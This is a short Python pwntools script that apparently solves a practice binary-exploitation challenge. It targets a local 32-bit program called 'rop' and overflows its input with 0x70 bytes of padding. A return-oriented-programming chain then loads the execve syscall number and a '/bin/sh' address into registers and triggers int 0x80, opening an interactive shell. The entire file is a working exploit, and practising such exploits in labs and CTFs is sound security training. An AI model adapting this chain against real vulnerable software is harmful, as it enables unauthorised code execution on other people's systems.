#!/usr/bin/env python3

from pathlib import Path

from pwn import context, flat, process

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT / "ret" / "rop"

OFFSET = 0x70

POP_EAX = 0x080BB196
POP_ECX_POP_EBX = 0x0806EB91
POP_EDX = 0x0806EB6A
INT_0X80 = 0x08049421
BINSH = 0x080BE408

SYS_EXECVE = 11

context.arch = "i386"
context.log_level = "info"


def payload() -> bytes:
    return flat(
        b"A" * OFFSET,
        POP_EAX, SYS_EXECVE,          # eax = 11
        POP_ECX_POP_EBX, 0, BINSH,    # ecx = 0, ebx = "/bin/sh"
        POP_EDX, 0,                   # edx = 0
        INT_0X80,                     # 触发系统调用
    )


def main() -> None:
    p = process(str(BIN))
    p.recvuntil(b"What do you plan to do?\n")
    p.sendline(payload())
    p.interactive()


if __name__ == "__main__":
    main()
